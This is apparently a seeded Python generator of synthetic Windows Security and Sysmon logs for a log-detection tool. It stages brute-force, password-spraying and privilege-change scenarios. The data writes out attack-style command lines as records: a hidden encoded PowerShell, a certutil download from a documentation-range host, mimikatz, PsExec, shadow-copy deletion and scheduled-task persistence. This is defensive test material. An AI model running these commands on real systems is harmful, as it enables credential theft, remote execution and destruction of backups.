"""Generate the SYNTHETIC sample datasets used by SentinelLogs.

Run:  python generate_samples.py

Everything here is invented. Attacker addresses use the RFC 5737 documentation
ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) which are reserved for
examples and never route on the internet. Internal addresses use 192.168.56.0/24
(a typical VirtualBox host-only lab network). Every record carries
DataOrigin = SYNTHETIC. The generator is seeded, so output is reproducible.
"""
from __future__ import annotations

import base64
import csv
import json
import random
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent
R = random.Random(20260314)
DAY = datetime(2026, 3, 14)  # all times are UTC


def at(h: int, m: int = 0, s: int = 0, ms: int = 0) -> datetime:
    return DAY + timedelta(hours=h, minutes=m, seconds=s, milliseconds=ms)


USERS = {  # user -> (workstation, ip)
    "jsmith": ("WS-LAB-03", "192.168.56.31"),
    "adoe": ("WS-LAB-01", "192.168.56.11"),
    "bwong": ("WS-LAB-02", "192.168.56.21"),
    "mpatel": ("WS-LAB-04", "192.168.56.41"),
    "svc_backup": ("SRV-LAB-02", "192.168.56.60"),
}
DC, FILESRV = "DC-LAB-01", "SRV-LAB-02"

# --------------------------------------------------------------------------- #
# Windows Security log events
# --------------------------------------------------------------------------- #
SEC: list[dict] = []


def sec(t: datetime, eid: int, computer: str, message: str, **kw) -> None:
    row = {"TimeCreated": t, "EventID": eid, "Computer": computer, "Channel": "Security",
           "SubjectUserName": "", "TargetUserName": "", "MemberName": "", "IpAddress": "", "LogonType": "",
           "Status": "", "NewProcessName": "", "ParentProcessName": "", "CommandLine": "",
           "Message": "SYNTHETIC: " + message, "DataOrigin": "SYNTHETIC"}
    row.update(kw)
    SEC.append(row)


def logon_ok(t, user, computer, ip, ltype=3):
    sec(t, 4624, computer, "An account was successfully logged on.", SubjectUserName=computer + "$",
        TargetUserName=user, IpAddress=ip, LogonType=ltype)


def logon_fail(t, user, computer, ip, status="0xC000006D"):
    sec(t, 4625, computer, "An account failed to log on.", SubjectUserName=computer + "$", TargetUserName=user,
        IpAddress=ip, LogonType=3, Status=status)


# --- normal background activity -------------------------------------------- #
for user, (ws, ip) in USERS.items():
    start = at(8, R.randint(0, 40), R.randint(0, 59))
    logon_ok(start, user, ws, "-", 2)
    if user == "svc_backup":
        sec(start, 4672, ws, "Special privileges assigned to new logon.", SubjectUserName=user)
    for _ in range(R.randint(10, 14)):  # file-server logons during the day
        t = at(8, 30) + timedelta(seconds=R.randint(0, 8 * 3600))
        logon_ok(t, user, FILESRV, ip, 3)
        sec(t + timedelta(minutes=R.randint(2, 40)), 4634, FILESRV, "An account was logged off.",
            TargetUserName=user, LogonType=3)
    sec(at(17, R.randint(0, 45), R.randint(0, 59)), 4634, ws, "An account was logged off.", TargetUserName=user, LogonType=2)

logon_ok(at(8, 5, 12), "administrator", DC, "192.168.56.5", 2)
sec(at(8, 5, 12), 4672, DC, "Special privileges assigned to new logon.", SubjectUserName="administrator")

# a few ordinary one-off typos (never enough to trigger an alert)
for (h, m, s, user, host) in [(9, 5, 20, "adoe", "WS-LAB-01"), (9, 48, 3, "bwong", "WS-LAB-02"),
                              (11, 12, 8, "adoe", "WS-LAB-01"), (11, 12, 41, "adoe", "WS-LAB-01"),
                              (13, 30, 55, "mpatel", "WS-LAB-04"), (15, 2, 17, "jsmith", "WS-LAB-03"),
                              (16, 45, 9, "bwong", "WS-LAB-02")]:
    logon_fail(at(h, m, s), user, FILESRV, USERS[user][1], "0xC000006A")

BENIGN_4688 = [("C:\\Windows\\System32\\notepad.exe", "C:\\Windows\\explorer.exe", "notepad.exe"),
               ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "C:\\Windows\\explorer.exe", "chrome.exe --profile-directory=Default"),
               ("C:\\Windows\\System32\\calc.exe", "C:\\Windows\\explorer.exe", "calc.exe"),
               ("C:\\Windows\\System32\\taskhostw.exe", "C:\\Windows\\System32\\svchost.exe", "taskhostw.exe")]
for _ in range(40):
    user = R.choice(["jsmith", "adoe", "bwong", "mpatel"])
    img, parent, cmd = R.choice(BENIGN_4688)
    sec(at(8, 30) + timedelta(seconds=R.randint(0, 9 * 3600)), 4688, USERS[user][0], "A new process has been created.",
        SubjectUserName=user, NewProcessName=img, ParentProcessName=parent, CommandLine=cmd)

# --- scenario 1: brute force against jsmith, then success from the same IP --- #
ATT1 = "203.0.113.45"
for i in range(9):
    logon_fail(at(10, 42, 10) + timedelta(seconds=15 * i), "jsmith", FILESRV, ATT1)
logon_ok(at(10, 45, 12), "jsmith", FILESRV, ATT1, 3)

# --- scenario 2: 6 failures against mpatel, account then locks out ------------ #
for i in range(6):
    logon_fail(at(12, 20, 5) + timedelta(seconds=40 * i), "mpatel", FILESRV, "192.168.56.77")
sec(at(12, 23, 50), 4740, DC, "A user account was locked out.", TargetUserName="mpatel", SubjectUserName=DC + "$")

# --- scenario 3: 6 failures against bwong from one IP; success from another IP - #
for i in range(6):
    logon_fail(at(13, 5, 30) + timedelta(seconds=30 * i), "bwong", FILESRV, "198.51.100.23")
logon_ok(at(13, 12, 40), "bwong", FILESRV, "192.168.56.21", 3)

# --- scenario 4: password spraying from 203.0.113.99 (2 tries x 6 accounts) ---- #
ATT2 = "203.0.113.99"
t = at(14, 5, 0)
for user in ["adoe", "bwong", "mpatel", "jsmith", "svc_backup", "administrator"]:
    for _ in range(2):
        logon_fail(t, user, DC, ATT2)
        t += timedelta(seconds=R.randint(12, 20))
logon_ok(t + timedelta(seconds=45), "svc_backup", DC, ATT2, 3)  # weak service password guessed

# --- scenario 5: account creation / privilege changes ------------------------- #
GROUP_DN = "CN={},CN=Users,DC=lab,DC=local"
sec(at(9, 15, 30), 4720, DC, "A user account was created.", SubjectUserName="administrator", TargetUserName="tempuser01")
sec(at(11, 30, 12), 4732, DC, "A member was added to a security-enabled local group.", SubjectUserName="administrator",
    TargetUserName="Backup Operators", MemberName=GROUP_DN.format("bwong"))
sec(at(11, 50, 2), 4732, DC, "A member was added to a security-enabled local group.", SubjectUserName="administrator",
    TargetUserName="Remote Desktop Users", MemberName=GROUP_DN.format("adoe"))
sec(at(16, 20, 41), 4720, DC, "A user account was created.", SubjectUserName="administrator", TargetUserName="svc_backup2")
sec(at(16, 22, 15), 4732, DC, "A member was added to a security-enabled local group.", SubjectUserName="administrator",
    TargetUserName="Administrators", MemberName=GROUP_DN.format("svc_backup2"))
sec(at(16, 19, 58), 4688, DC, "A new process has been created.", SubjectUserName="administrator",
    NewProcessName="C:\\Windows\\System32\\net.exe", ParentProcessName="C:\\Windows\\System32\\cmd.exe",
    CommandLine="net user svc_backup2 ExamplePass-NotReal1 /add")

SEC.sort(key=lambda r: r["TimeCreated"])

# --------------------------------------------------------------------------- #
# Sysmon events
# --------------------------------------------------------------------------- #
SYS: list[dict] = []
PID = [4000]


def sysmon(t: datetime, eid: int, computer: str, user: str, **kw) -> None:
    PID[0] += R.randint(4, 40)
    row = {"UtcTime": t, "EventID": eid, "Computer": computer, "Channel": "Microsoft-Windows-Sysmon/Operational",
           "User": f"LABCORP\\{user}", "ProcessId": PID[0], "DataOrigin": "SYNTHETIC"}
    row.update(kw)
    SYS.append(row)


def proc(t, computer, user, image, cmd, parent):
    sysmon(t, 1, computer, user, Image=image, CommandLine=cmd, ParentImage=parent, ParentProcessId=PID[0] - 4)


CHROME = "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"
SYS32 = "C:\\Windows\\System32\\"
BENIGN_PROCS = [
    (CHROME, CHROME + " --type=renderer --lang=en-US", "C:\\Windows\\explorer.exe"),
    ("C:\\Program Files\\Microsoft VS Code\\Code.exe", "Code.exe --reuse-window", "C:\\Windows\\explorer.exe"),
    (SYS32 + "svchost.exe", "svchost.exe -k netsvcs -p -s Schedule", SYS32 + "services.exe"),
    (SYS32 + "notepad.exe", "notepad.exe C:\\Users\\Public\\notes.txt", "C:\\Windows\\explorer.exe"),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "OUTLOOK.EXE /recycle", "C:\\Windows\\explorer.exe"),
    (SYS32 + "conhost.exe", "conhost.exe 0xffffffff -ForceV1", SYS32 + "cmd.exe"),
    (SYS32 + "taskhostw.exe", "taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}", SYS32 + "svchost.exe"),
    ("C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE", SYS32 + "userinit.exe"),
]
for _ in range(180):
    user = R.choice(["jsmith", "adoe", "bwong", "mpatel"])
    img, cmd, parent = R.choice(BENIGN_PROCS)
    proc(at(8, 30) + timedelta(seconds=R.randint(0, 9 * 3600), milliseconds=R.randint(0, 999)),
         USERS[user][0], user, img, cmd, parent)

for _ in range(60):  # normal network, file, registry, DNS activity
    user = R.choice(["jsmith", "adoe", "bwong", "mpatel"])
    host = USERS[user][0]
    t = at(8, 30) + timedelta(seconds=R.randint(0, 9 * 3600), milliseconds=R.randint(0, 999))
    sysmon(t, 3, host, user, Image=CHROME, SourceIp=USERS[user][1], DestinationIp="198.51.100.10", DestinationPort=443, Protocol="tcp")
    sysmon(t + timedelta(seconds=2), 22, host, user, Image=CHROME, QueryName="updates.example.test")
    if R.random() < 0.5:
        sysmon(t + timedelta(seconds=4), 11, host, user, Image=CHROME,
               TargetFilename=f"C:\\Users\\{user}\\AppData\\Local\\Temp\\chrome_{R.randint(1000, 9999)}.tmp")
    if R.random() < 0.3:
        sysmon(t + timedelta(seconds=5), 13, host, user, Image="C:\\Windows\\explorer.exe",
               TargetObject="HKU\\S-1-5-21-0\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs")

PS = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
ENC = base64.b64encode("Write-Output 'SYNTHETIC TEST ONLY'".encode("utf-16-le")).decode()
# Suspicious-looking (but harmless, invented) activity
proc(at(10, 38, 21, 482), "WS-LAB-03", "jsmith", PS, f"powershell.exe -NoP -W Hidden -enc {ENC}", WORD)
sysmon(at(10, 38, 23, 100), 3, "WS-LAB-03", "jsmith", Image=PS, SourceIp="192.168.56.31", DestinationIp="203.0.113.50", DestinationPort=8080, Protocol="tcp")
proc(at(10, 41, 5, 12), "WS-LAB-03", "jsmith", SYS32 + "certutil.exe",
     "certutil.exe -urlcache -split -f http://203.0.113.50/test.txt C:\\Windows\\Temp\\test.txt", SYS32 + "cmd.exe")
sysmon(at(10, 41, 6, 300), 11, "WS-LAB-03", "jsmith", Image=SYS32 + "certutil.exe", TargetFilename="C:\\Windows\\Temp\\test.txt")
proc(at(11, 5, 44, 90), "WS-LAB-03", "jsmith", "C:\\Users\\Public\\Tools\\mimikatz.exe", "mimikatz.exe", SYS32 + "cmd.exe")
proc(at(12, 40, 3, 7), "SRV-LAB-02", "administrator", "C:\\Tools\\PsExec.exe", "PsExec.exe \\\\SRV-LAB-02 -s cmd.exe", SYS32 + "cmd.exe")
proc(at(13, 50, 30, 450), "SRV-LAB-02", "administrator", SYS32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", SYS32 + "cmd.exe")
proc(at(15, 10, 9, 1), "WS-LAB-02", "bwong", SYS32 + "schtasks.exe",
     "schtasks.exe /create /tn \"SyntheticTask\" /tr notepad.exe /sc daily", SYS32 + "cmd.exe")
proc(at(16, 19, 58, 200), DC, "administrator", SYS32 + "net.exe", "net user svc_backup2 ExamplePass-NotReal1 /add", SYS32 + "cmd.exe")
# the same command repeated within minutes -> grouped into the same alert
proc(at(10, 41, 40, 0), "WS-LAB-03", "jsmith", SYS32 + "certutil.exe",
     "certutil.exe -urlcache -split -f http://203.0.113.50/test.txt C:\\Windows\\Temp\\test.txt", SYS32 + "cmd.exe")

SYS.sort(key=lambda r: r["UtcTime"])


# --------------------------------------------------------------------------- #
# Writers
# --------------------------------------------------------------------------- #
def us_time(dt: datetime) -> str:  # typical Windows export, no timezone
    return dt.strftime("%m/%d/%Y %I:%M:%S %p")


def write_security_csv() -> None:
    cols = ["TimeCreated", "EventID", "Computer", "Channel", "SubjectUserName", "TargetUserName", "MemberName",
            "IpAddress", "LogonType", "Status", "NewProcessName", "ParentProcessName", "CommandLine", "Message", "DataOrigin"]
    with open(OUT / "windows_security_sample.csv", "w", newline="", encoding="utf-8") as fh:
        w = csv.DictWriter(fh, fieldnames=cols)
        w.writeheader()
        for r in SEC:
            w.writerow({**r, "TimeCreated": us_time(r["TimeCreated"])})


def sysmon_json(r: dict) -> dict:
    return {**r, "UtcTime": r["UtcTime"].strftime("%Y-%m-%d %H:%M:%S.") + f"{r['UtcTime'].microsecond // 1000:03d}"}


def security_json(r: dict) -> dict:
    out = {k: v for k, v in r.items() if v != ""}
    out["TimeCreated"] = r["TimeCreated"].strftime("%Y-%m-%dT%H:%M:%S.000Z")
    return out


def main() -> None:
    write_security_csv()
    (OUT / "sysmon_sample.json").write_text(json.dumps([sysmon_json(r) for r in SYS], indent=1), encoding="utf-8")
    combined = sorted([(r["TimeCreated"], security_json(r)) for r in SEC] + [(r["UtcTime"], sysmon_json(r)) for r in SYS],
                      key=lambda x: x[0])
    (OUT / "full_demo_dataset.json").write_text(json.dumps([c[1] for c in combined], indent=1), encoding="utf-8")
    print(f"security events: {len(SEC)}  sysmon events: {len(SYS)}  combined: {len(combined)}")


if __name__ == "__main__":
    main()
